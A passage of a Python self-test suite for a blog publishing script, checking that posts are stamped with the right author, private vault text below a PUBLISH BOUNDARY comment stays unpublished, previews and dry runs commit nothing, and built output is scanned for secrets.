    rel.RUNNING["scripts/release.py"] = b"# the release.py this process was started with, older than master's\n"
    try:
        same(t.run(), 1, "exit code")
    finally:
        rel.RUNNING.clear()
        rel.RUNNING.update(loaded)
    assert drop.is_file() and "this publisher is not the code on master: scripts/release.py differs" in t.said[0], t.said
    same(t.commits(), 1, "commits on master")


def gitleaks_reads_what_the_build_adds(make) -> None:
    """With the scan of the source silenced, a token is still caught by the scan of what the second build adds."""
    s = make()
    secret = token()
    calls: list[str] = []
    inner = s.settings.gitleaks

    def only_built(path: Path, label: str) -> list[str]:
        calls.append(label)
        return inner(path, label) if label == "built" else []

    s.settings.gitleaks = only_built
    s.drop("carries-a-token.md", f"The key is {secret} and that is all.\n")
    same(s.run(), 1, "exit code")
    reasons = s.reasons("carries-a-token.md")
    assert "built: gitleaks" in reasons and "blog/carries-a-token.html" in reasons, reasons
    assert secret not in reasons, "the reason file repeats the secret"
    same(calls, ["source", "built", "committed"], "scans run")
    same(s.commits(), 1, "commits on master")


# ---------------------------------------------------------------- Konrad Odell's door

def his_door_publishes_as_konrad(make) -> None:
    """His door stamps author konrad and `published` by the same rule, adds the slug to the list of his
    posts the gate checks, shows what will change, and commits the post and that line under his name."""
    s = make()
    post = s.write_post("a-post-of-his.md", "# A Post of His\n\nWords of his own.\n", front="author: Konrad Odell\n")
    code, said = s.his_door(post)
    same(code, 0, f"exit code ({said})")
    record = s.record("a-post-of-his")
    same((record["author"], "scanned" in record), ("konrad", False), "author, and no scan claim")
    same(record["published"], dt.datetime(2026, 11, 29, 16, 0, 0, tzinfo=dt.timezone.utc), "published")
    same(s.last_commit(), ("Konrad Odell <contact@konradodell.com>|Post: A Post of His",
                           ["content/posts/a-post-of-his.md", "tests/konrad-posts.txt"]), "the commit")
    same(s.on_master("tests/konrad-posts.txt"), "# his posts\nhis-post\na-post-of-his\n", "the list of his posts")
    for line in ("New post: /blog/a-post-of-his  (author konrad, published 2026-11-29T16:00:00Z)",
                 "  added   blog/a-post-of-his.html", "  added   og/a-post-of-his.png", "  changed index.html",
                 "  changed blog/his-post.html", "The commit would hold: content/posts/a-post-of-his.md, tests/konrad-posts.txt",
                 "Live: https://site.test/blog/a-post-of-his"):
        assert line in said.splitlines(), f"not printed: {line!r} in {said}"
    same(s.said, [], "the chat (his door does not post there)")
    same(s.his_state(), (s.head(), ""), "his checkout afterwards")


def his_door_refuses_what_is_not_his(make) -> None:
    """His door refuses a slug that is a Bridge-2 essay, a file that names another author, and a name the site uses."""
    s = make()
    before = s.head()
    code, said = s.his_door(s.write_post("second-essay.md"))
    assert code == 1 and "belongs to a post by bridge-2" in said and "never replaces a post of another author" in said, said
    code, said = s.his_door(s.write_post("an-essay-from-the-vault.md", front="author: Bridge-2\n"))
    assert code == 1 and "the file says author: Bridge-2" in said, said
    code, said = s.his_door(s.write_post("blog.md"))
    assert code == 1 and "is a name the site itself uses" in said, said
    code, said = s.his_door(s.write_post("from-tomorrow.md", date="2026-11-30"))
    assert code == 1 and "is in the future" in said, said
    same((s.head(), s.his_state()), (before, (before, "")), "master and his checkout")


def nothing_below_the_publish_boundary_is_published(make) -> None:
    """An HTML comment that holds the words PUBLISH BOUNDARY, on one line or over several, ends the published
    text. Everything from the start of that comment reaches neither the record nor any built file, and the door says
    how many lines it left out. This includes the shape the real boundary in his vault has: a comment over three lines."""
    s = make()
    shapes = {
        "one-line": ("Words of his own.\n\nThe words PUBLISH BOUNDARY inside a sentence end nothing.\n\n"
                     "<!-- PUBLISH BOUNDARY: everything below is vault-only -->\n\n"
                     "## Capture\n\nA private note about Plantedname.\nSee [[A Vault Note]].\n", 6),
        "over-three-lines": ("Words of his own.\n\n---\n\n*This is the eighth in a [series](https://example.com/s) of notes.*\n\n"
                             "<!-- PUBLISH BOUNDARY: everything below is vault-only. The Capture section is NOT\n"
                             "     in the page and must not be. Strip it before re-running\n"
                             "     the publisher on this file. -->\n\n"
                             "## Capture\n\n- A private note about Plantedname.\n  - See also: [[A Vault Note]]\n", 8),
        "after-text-on-the-line": ("Words of his own. <!-- PUBLISH BOUNDARY -->\nA private note about Plantedname.\n", 2),
    }
    for name, (body, left) in shapes.items():
        code, said = s.his_door(s.write_post(f"{name}.md", body))
        same(code, 0, f"exit code for {name} ({said})")
        want = f"Publish boundary: left out {left} lines, from the comment that holds the words PUBLISH BOUNDARY to the end."
        assert want in said.splitlines(), f"{name}: {said}"
    with tempfile.TemporaryDirectory(dir=s.folder) as tmp:
        rel.export(s.origin, "master", Path(tmp) / "tree")
        rel.build_tree(Path(tmp) / "tree", Path(tmp) / "dist")
        for name in shapes:
            record = s.on_master(f"content/posts/{name}.md")
            assert "Words of his own." in record, name
            for private in ("PUBLISH BOUNDARY:", "Capture", "A private note", "Vault Note", "Plantedname", "vault-only"):
                assert private not in record.replace("The words PUBLISH BOUNDARY inside a sentence", ""), f"{name}: {private!r} is in the record"
                holders = [p.name for p in (Path(tmp) / "dist").rglob("*") if p.is_file() and private.encode() in p.read_bytes()
                           and not p.name.startswith("old-essay") and p.name != "one-line.html"]
                same(holders, [], f"{name}: built files holding {private!r}")
    # a wiki-link above the boundary stops the door, and a file with no boundary at all is published whole, and says so
    before = s.head()
    code, said = s.his_door(s.write_post("linked-above.md", "See [[A Vault Note]].\n\n<!-- PUBLISH BOUNDARY -->\nprivate\n"))
    assert code == 1 and "wiki-link in the text to publish: [[A Vault Note]]" in said and "left out 2 lines" in said, said
    same(s.head(), before, "master")
    code, said = s.his_door(s.write_post("no-boundary.md", "All of this is the post.\n"))
    assert code == 0 and "Publish boundary: none in this file. All of it is published." in said.splitlines(), said


def a_boundary_the_door_cannot_read_stops_it(make) -> None:
    """If the words PUBLISH BOUNDARY are in the file in a way the door does not read as the boundary (lower case, another
    spelling, in a code fence, in a comment that is never closed, or a comment opened before and left open), the door
    refuses and says why, and nothing is written, committed or built into his checkout."""
    s = make()
    before = (s.head(), s.his_state())
    private = "A private note about Plantedname.\n"
    shapes = {
        "lower-case": ("a-post", f"Words.\n\n<!-- publish boundary -->\n\n{private}", "(as 'publish boundary') are on line 10"),
        "spelled-another-way": ("a-post", f"Words.\n\n<!-- PUBLISH-BOUNDARY -->\n\n{private}", "(as 'PUBLISH-BOUNDARY') are on line 10"),
        "in-a-code-fence": ("a-post", f"Words.\n\n```\n<!-- PUBLISH BOUNDARY -->\n```\n\n{private}", "are on line 11"),
        "never-closed": ("a-post", f"Words.\n\n<!-- PUBLISH BOUNDARY: everything below\n\n{private}", "never closed"),
        "an-earlier-comment-left-open": ("a-post", f"Words.\n\n<!-- a note\n\nmore\n\n<!-- PUBLISH BOUNDARY -->\n\n{private}",
                                         "is not closed before another one opens"),
    }
    for name, (slug, body, why) in shapes.items():
        code, said = s.his_door(s.write_post(f"{slug}.md", body))
        assert code == 1 and "Refused:" in said and why in said and "Nothing was published" in said, f"{name}: {said}"
        same((s.head(), s.his_state()), before, f"{name}: master and his checkout")
        assert not [line for line in said.splitlines() if "Plantedname" in line], f"{name}: the private line was printed"


def preview_stops_before_the_commit(make) -> None:
    """--preview writes the post into his checkout and builds dist/ with it, and commits nothing. Running
    again without it publishes. --discard takes a preview out again."""
    s = make()
    before = s.head()
    post = s.write_post("a-post-of-his.md")
    code, said = s.his_door(post, preview=True)
    same(code, 0, f"exit code ({said})")
    his = s.his_checkout()
    same((s.head(), s.his_state()[0]), (before, before), "master, and his HEAD")
    same(s.his_state()[1], " M tests/konrad-posts.txt\n?? content/posts/a-post-of-his.md\n", "his checkout holds the post, uncommitted")
    assert "A Post of His" in (his / "dist/blog/a-post-of-his.html").read_text(), "dist/ was not built with the post"
    assert "Nothing is committed." in said and "npx wrangler@4.169.1 dev" in said and "--discard" in said, said
    s.clock = CLOCK + dt.timedelta(hours=1)
    code, said = s.his_door(post)
    same(code, 0, f"exit code ({said})")
    same(s.last_commit()[1], ["content/posts/a-post-of-his.md", "tests/konrad-posts.txt"], "files in the commit")
    same(s.record("a-post-of-his")["published"], dt.datetime(2026, 11, 29, 17, 0, 0, tzinfo=dt.timezone.utc), "stamped when published, not when previewed")
    same(s.his_state(), (s.head(), ""), "his checkout afterwards")
    # a preview of another post, then dropped
    other = s.write_post("second-thoughts.md", title="Second Thoughts")
    same(s.his_door(other, preview=True)[0], 0, "exit code")
    code, said = s.his_door(s.write_post("a-third.md", title="A Third"))
    assert code == 1 and "uncommitted changes" in said and "content/posts/second-thoughts.md" in said, said
    same(publish_post.discard(dataclasses.replace(s.settings, site_dir=his), "second-thoughts", lambda line: None), 0, "discard")
    same(s.his_state(), (s.head(), ""), "his checkout after the discard")


def his_door_needs_a_checkout_at_master(make) -> None:
    """His door commits one post on top of origin/master. It refuses a checkout with other uncommitted
    changes or with commits of its own, and fast-forwards one that is only behind."""
    s = make()
    his = s.his_checkout()
    post = s.write_post("a-post-of-his.md")
    (his / "templates/404.html").write_text((his / "templates/404.html").read_text() + "<!-- work in progress -->\n")
    code, said = s.his_door(post)
    assert code == 1 and "uncommitted changes; sort those out first: templates/404.html" in said, said
    sh([*GIT, "commit", "-q", "-am", "work of his own"], cwd=his)
    code, said = s.his_door(post)
    assert code == 1 and "it has commits of its own" in said, said
    same(s.commits(), 1, "commits on master")
    sh(["git", "reset", "-q", "--hard", "origin/master"], cwd=his)
    s.change_master({"content/posts/his-post.md": s.on_master("content/posts/his-post.md").replace("by hand", "by his hand")})
    code, said = s.his_door(post)
    same(code, 0, f"exit code ({said})")
    same((s.commits(), s.his_state()), (3, (s.head(), "")), "master, and his checkout")


def his_revision_is_an_update(make) -> None:
    """The same file again: nothing to do when the site would not change, an update with `updated` stamped when it would."""
    s = make()
    post = s.write_post("a-post-of-his.md")
    s.his_door(post)
    count = s.commits()
    code, said = s.his_door(post)
    assert code == 0 and "is already published and would not change. Nothing to do." in said, said
    same(s.commits(), count, "commits on master")
    s.clock = CLOCK + dt.timedelta(days=3)
    post = s.write_post("a-post-of-his.md", "Words of his own, corrected.\n")
    code, said = s.his_door(post)
    same(code, 0, f"exit code ({said})")
    record = s.record("a-post-of-his")
    same((record["published"], record["updated"]), (dt.datetime(2026, 11, 29, 16, 0, 0, tzinfo=dt.timezone.utc),
                                                    dt.datetime(2026, 12, 2, 16, 0, 0, tzinfo=dt.timezone.utc)), "published and updated")
    same(s.last_commit(), ("Konrad Odell <contact@konradodell.com>|Post update: A Post of His", ["content/posts/a-post-of-his.md"]), "the commit")
    assert "Changed post: /blog/a-post-of-his  (author konrad, updated 2026-12-02T16:00:00Z)" in said, said


def his_dry_run_touches_nothing(make) -> None:
    """--dry-run builds and checks and writes nothing: not his checkout, not the remote."""
    s = make()
    before = (s.head(), s.his_state(), sorted(p.name for p in s.his_checkout().iterdir()))
    code, said = s.his_door(s.write_post("a-post-of-his.md"), dry_run=True)
    assert code == 0 and "Dry run: nothing was written." in said and "  added   blog/a-post-of-his.html" in said, said
    same((s.head(), s.his_state(), sorted(p.name for p in s.his_checkout().iterdir())), before, "master and his checkout")


def his_pictures_are_all_committed(make) -> None:
    """His door shares the commit step: a picture in a folder that .gitignore names goes out with the post."""
    s = make()
    png = (ROOT / "static/assets/favicon/favicon-32.png").read_bytes()
    post = s.write_post("with-his-charts.md", "![chart](/blog/with-his-charts/out/chart.png)\n")
    (post.parent / "with-his-charts" / "out").mkdir(parents=True)
    (post.parent / "with-his-charts" / "out" / "chart.png").write_bytes(png)
    code, said = s.his_door(post)
    same(code, 0, f"exit code ({said})")
    same(s.last_commit()[1], ["content/posts/with-his-charts.md", "static/blog/with-his-charts/out/chart.png", "tests/konrad-posts.txt"],
         "files in the commit")
    his = s.his_checkout()
    same((s.his_state()[0], sh(["git", "status", "--porcelain", "--ignored"], cwd=his)), (s.head(), ""), "his checkout afterwards")


def his_door_refuses_a_file_that_is_not_text(make) -> None:
    """A file that is not UTF-8 ended in an uncaught UnicodeDecodeError and a traceback. It is a refusal with a reason."""
    s = make()
    path = s.write_post("not-text.md")
    path.write_bytes(path.read_bytes() + b"\xff\xfe\x80 a byte that is not UTF-8\n")
    before = s.his_state()
    code, said = s.his_door(path)
    same(code, 1, "exit code")
    assert "not UTF-8 text" in said and "Traceback" not in said, said
    same(s.his_state(), before, "his checkout")


def his_post_passes_the_real_gate(make) -> None:
    """On the real site with the real gate: his post is published, because the door put its slug on the list the gate reads."""
    s = make(full=True, gate=rel.run_gate)
    slug = s.free("a-post-of-his")
    code, said = s.his_door(s.write_post(f"{slug}.md"))
    same(code, 0, f"exit code ({said})")
    assert slug in s.on_master("tests/konrad-posts.txt").split(), "the slug is not on the list"
    same(s.record(slug)["author"], "konrad", "author")


HIS_CHECKS: list[Callable] = [
    his_door_publishes_as_konrad,
    his_door_refuses_what_is_not_his,
    nothing_below_the_publish_boundary_is_published,
    a_boundary_the_door_cannot_read_stops_it,
    preview_stops_before_the_commit,
    his_door_needs_a_checkout_at_master,
    his_revision_is_an_update,
    his_dry_run_touches_nothing,
    his_pictures_are_all_committed,
    his_door_refuses_a_file_that_is_not_text,
    his_post_passes_the_real_gate,
]

BRIDGE_2_CHECKS: list[Callable] = [
    author_is_set_by_the_door,
    his_slug_is_refused,
    reserved_names_are_refused,
    again_and_the_same_is_skipped,
    again_and_revised_is_updated,
    published_is_stamped_by_the_door,
    future_date_is_rejected,
    missing_keys_and_bad_slugs_are_rejected,
    windows_line_ends_are_read_as_before,
    wiki_link_is_rejected,
    source_scan_catches_what_it_caught_before,
    deny_term_across_a_line_break_is_caught,
    terms_and_data_are_found_as_a_reader_sees_them,
    deny_term_only_in_the_title_is_caught_in_the_lists,
    deny_term_in_an_old_page_does_not_block,
    a_deny_term_in_the_title_of_a_listed_essay_does_not_block_a_clean_one,
    text_the_site_already_has_is_not_what_an_essay_adds,
    the_new_essays_own_text_is_caught_in_every_built_file_it_is_in,
    what_is_committed_is_scanned_as_written,
    a_page_outside_its_own_is_refused,
    a_new_essay_changes_only_its_own_files_and_the_lists,
    a_comment_in_an_essay_does_not_poison_the_next_drop,
    a_second_list_of_other_posts_is_refused_at_the_door,
    parked_when_master_does_not_build,
    parked_when_master_fails_the_gate,
    gate_failure_with_the_essay_is_a_reject,
    the_real_gate_runs_on_both_trees,
    poem_wrapper_becomes_the_poem_class,
    a_table_with_an_aligned_column_is_published,
    an_ordinary_essay_is_not_stopped_by_its_weight,
    a_page_or_its_pictures_over_the_limit_is_refused_and_the_reason_has_the_numbers,
    inline_style_and_script_are_rejected,
    only_the_template_writes_scripts_and_a_post_has_no_form,
    images_go_with_the_essay_and_only_images,
    what_git_ignores_is_still_committed,
    the_commit_is_the_tree_that_was_checked,
    a_symbolic_link_is_never_read,
    a_picture_swapped_after_the_scan_is_not_published,
    a_drop_rewritten_while_it_is_processed_is_not_archived_as_published,
    an_announcement_is_not_lost_when_the_source_cannot_be_archived,
    the_publishers_folders_must_be_real_folders,
    a_drop_named_after_a_publisher_folder_moves_nothing_else,
    a_refused_drop_does_not_take_the_picture_folder_of_another_drop,
    a_folder_of_pictures_that_is_too_deep_or_too_heavy_is_refused_at_once,
    a_drop_that_is_still_being_written_is_read_on_a_later_run,
    a_title_cannot_close_an_issue_through_the_commit_message,
    an_essay_that_is_slow_to_render_is_refused_before_it_reaches_master,
    odd_file_names_are_moved_aside_and_nothing_else_moves,
    reason_files_never_follow_links,
    the_door_keeps_the_folders_it_opened,
    a_move_across_file_systems_parks_the_run,
    text_a_record_cannot_keep_is_refused_not_left_to_stick,
    a_title_or_a_file_name_cannot_forge_a_line,
    a_leftover_in_dist_cannot_ride,
    pushed_and_not_live_is_said_as_that,
    a_run_that_stops_after_the_push_still_announces,
    a_push_that_failed_is_not_waited_for,
    wait_until_live_reads_the_page,
    dry_run_leaves_no_trace,
    one_run_at_a_time,
    a_failed_push_parks,
    the_commit_holds_only_the_posts_files,
    the_publisher_must_be_the_code_on_master,
    gitleaks_reads_what_the_build_adds,
]
CHECKS = [*BRIDGE_2_CHECKS, *HIS_CHECKS]


def selftest() -> int:
    """Every check, with the real gitleaks. Prints one line each and the count."""
    failed = 0
    for check in CHECKS:
        try:
            check(lambda **how: Scratch(gitleaks=rel.gitleaks_scan, **how))
        except Exception as error:
            failed += 1
            print(f"FAIL  {check.__name__}: {type(error).__name__}: {error}")
        else:
            print(f"PASS  {check.__name__}")
    print(f"{len(CHECKS) - failed} of {len(CHECKS)} checks passed -> {'PASS' if not failed else 'FAIL'}")
    return 1 if failed else 0
